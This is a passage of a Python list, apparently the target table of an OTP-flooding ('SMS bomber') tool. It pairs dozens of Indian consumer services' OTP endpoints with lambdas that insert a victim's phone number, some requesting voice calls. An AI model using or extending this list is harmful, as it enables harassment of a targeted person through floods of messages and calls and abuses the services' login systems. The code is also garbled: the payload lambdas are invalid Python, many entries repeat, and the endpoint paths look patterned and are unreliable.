    {'name': 'Shiprocket Call', 'url': 'https://shiprocket.in/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Ajio WhatsApp', 'url': 'https://ajio.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Amazon SMS', 'url': 'https://amazon.in/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Shiprocket SMS', 'url': 'https://shiprocket.in/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Paytm SMS', 'url': 'https://paytm.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Dmart Call', 'url': 'https://dmart.ready.in/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Gokwik WhatsApp', 'url': 'https://gokwik.co/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Uber SMS', 'url': 'https://uber.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Shiprocket Call', 'url': 'https://shiprocket.in/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Tatacapital SMS', 'url': 'https://tatacapital.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Rapido SMS', 'url': 'https://rapido.bike/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Oyorooms SMS', 'url': 'https://oyorooms.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Phonepe SMS', 'url': 'https://phonepe.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Doubtnut WhatsApp', 'url': 'https://doubtnut.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Ajio SMS', 'url': 'https://ajio.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Instamart SMS', 'url': 'https://instamart.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Doubtnut Call', 'url': 'https://doubtnut.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Olacabs SMS', 'url': 'https://olacabs.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Tatacapital SMS', 'url': 'https://tatacapital.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Tatacapital SMS', 'url': 'https://tatacapital.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Rapido WhatsApp', 'url': 'https://rapido.bike/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Phonepe WhatsApp', 'url': 'https://phonepe.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Myntra WhatsApp', 'url': 'https://myntra.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Ajio WhatsApp', 'url': 'https://ajio.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Cred Call', 'url': 'https://cred.club/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Nykaa Call', 'url': 'https://nykaa.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Wakefit Call', 'url': 'https://wakefit.co/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Makemytrip WhatsApp', 'url': 'https://makemytrip.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Zepto SMS', 'url': 'https://zepto.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Blinkit SMS', 'url': 'https://blinkit.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Gokwik WhatsApp', 'url': 'https://gokwik.co/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Shiprocket SMS', 'url': 'https://shiprocket.in/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Flipkart WhatsApp', 'url': 'https://flipkart.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Newme WhatsApp', 'url': 'https://newme.asia/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Swiggy SMS', 'url': 'https://swiggy.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Pharmeasy Call', 'url': 'https://pharmeasy.in/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Newme Call', 'url': 'https://newme.asia/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Blinkit SMS', 'url': 'https://blinkit.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Tatacapital WhatsApp', 'url': 'https://tatacapital.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Uber WhatsApp', 'url': 'https://uber.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Swiggy SMS', 'url': 'https://swiggy.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Uber Call', 'url': 'https://uber.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Blinkit Call', 'url': 'https://blinkit.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Rapido SMS', 'url': 'https://rapido.bike/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Ajio Call', 'url': 'https://ajio.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Wakefit WhatsApp', 'url': 'https://wakefit.co/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Newme SMS', 'url': 'https://newme.asia/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Newme SMS', 'url': 'https://newme.asia/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Shiprocket SMS', 'url': 'https://shiprocket.in/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Amazon Call', 'url': 'https://amazon.in/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Shiprocket Call', 'url': 'https://shiprocket.in/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Makemytrip Call', 'url': 'https://makemytrip.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Phonepe WhatsApp', 'url': 'https://phonepe.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Nykaa SMS', 'url': 'https://nykaa.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': '1Mg WhatsApp', 'url': 'https://1mg.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Shiprocket WhatsApp', 'url': 'https://shiprocket.in/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Api-Gateway WhatsApp', 'url': 'https://api-gateway.juno.lenskart.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Jupiter Call', 'url': 'https://jupiter.money/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Shiprocket WhatsApp', 'url': 'https://shiprocket.in/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Doubtnut Call', 'url': 'https://doubtnut.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Cred SMS', 'url': 'https://cred.club/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Api-Gateway SMS', 'url': 'https://api-gateway.juno.lenskart.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Uber Call', 'url': 'https://uber.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Shiprocket SMS', 'url': 'https://shiprocket.in/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Instamart WhatsApp', 'url': 'https://instamart.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Zepto Call', 'url': 'https://zepto.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Olacabs WhatsApp', 'url': 'https://olacabs.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Instamart WhatsApp', 'url': 'https://instamart.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Nykaa WhatsApp', 'url': 'https://nykaa.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Wakefit SMS', 'url': 'https://wakefit.co/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Shiprocket WhatsApp', 'url': 'https://shiprocket.in/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Nykaa WhatsApp', 'url': 'https://nykaa.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Olacabs Call', 'url': 'https://olacabs.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Rapido WhatsApp', 'url': 'https://rapido.bike/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Makemytrip Call', 'url': 'https://makemytrip.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Gokwik Call', 'url': 'https://gokwik.co/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Wakefit Call', 'url': 'https://wakefit.co/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Olacabs Call', 'url': 'https://olacabs.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Pharmeasy SMS', 'url': 'https://pharmeasy.in/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Swiggy Call', 'url': 'https://swiggy.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Uber Call', 'url': 'https://uber.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Cred Call', 'url': 'https://cred.club/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Goibibo WhatsApp', 'url': 'https://goibibo.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Uber Call', 'url': 'https://uber.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Khatabook WhatsApp', 'url': 'https://khatabook.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Nykaa SMS', 'url': 'https://nykaa.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Bigbasket Call', 'url': 'https://bigbasket.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Goibibo Call', 'url': 'https://goibibo.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Paytm Call', 'url': 'https://paytm.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Doubtnut WhatsApp', 'url': 'https://doubtnut.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Cred WhatsApp', 'url': 'https://cred.club/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Dmart WhatsApp', 'url': 'https://dmart.ready.in/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Pokerbaazi SMS', 'url': 'https://pokerbaazi.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Cred SMS', 'url': 'https://cred.club/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Myntra Call', 'url': 'https://myntra.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Paytm SMS', 'url': 'https://paytm.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Doubtnut Call', 'url': 'https://doubtnut.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Phonepe SMS', 'url': 'https://phonepe.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Instamart Call', 'url': 'https://instamart.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Zomato Call', 'url': 'https://zomato.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Amazon WhatsApp', 'url': 'https://amazon.in/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Paytm WhatsApp', 'url': 'https://paytm.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Instamart WhatsApp', 'url': 'https://instamart.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Bigbasket SMS', 'url': 'https://bigbasket.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Newme SMS', 'url': 'https://newme.asia/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Makemytrip Call', 'url': 'https://makemytrip.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Paytm SMS', 'url': 'https://paytm.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Doubtnut WhatsApp', 'url': 'https://doubtnut.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Newme Call', 'url': 'https://newme.asia/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Blinkit WhatsApp', 'url': 'https://blinkit.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Jupiter SMS', 'url': 'https://jupiter.money/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Zivame WhatsApp', 'url': 'https://zivame.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Olacabs SMS', 'url': 'https://olacabs.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Instamart SMS', 'url': 'https://instamart.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Khatabook WhatsApp', 'url': 'https://khatabook.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Myntra SMS', 'url': 'https://myntra.com/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Khatabook Call', 'url': 'https://khatabook.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Wakefit WhatsApp', 'url': 'https://wakefit.co/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Phonepe SMS', 'url': 'https://phonepe.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Shiprocket Call', 'url': 'https://shiprocket.in/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Api-Gateway SMS', 'url': 'https://api-gateway.juno.lenskart.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Bigbasket Call', 'url': 'https://bigbasket.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Amazon WhatsApp', 'url': 'https://amazon.in/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Wakefit WhatsApp', 'url': 'https://wakefit.co/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Cred Call', 'url': 'https://cred.club/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Tatacapital Call', 'url': 'https://tatacapital.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Goibibo Call', 'url': 'https://goibibo.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Instamart Call', 'url': 'https://instamart.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Khatabook Call', 'url': 'https://khatabook.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Paytm WhatsApp', 'url': 'https://paytm.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Rapido Call', 'url': 'https://rapido.bike/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Nykaa WhatsApp', 'url': 'https://nykaa.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Tatacapital SMS', 'url': 'https://tatacapital.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Khatabook SMS', 'url': 'https://khatabook.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Api-Gateway SMS', 'url': 'https://api-gateway.juno.lenskart.com/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Olacabs SMS', 'url': 'https://olacabs.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Oyorooms SMS', 'url': 'https://oyorooms.com/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Phonepe WhatsApp', 'url': 'https://phonepe.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Instamart SMS', 'url': 'https://instamart.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Pokerbaazi SMS', 'url': 'https://pokerbaazi.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Newme SMS', 'url': 'https://newme.asia/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
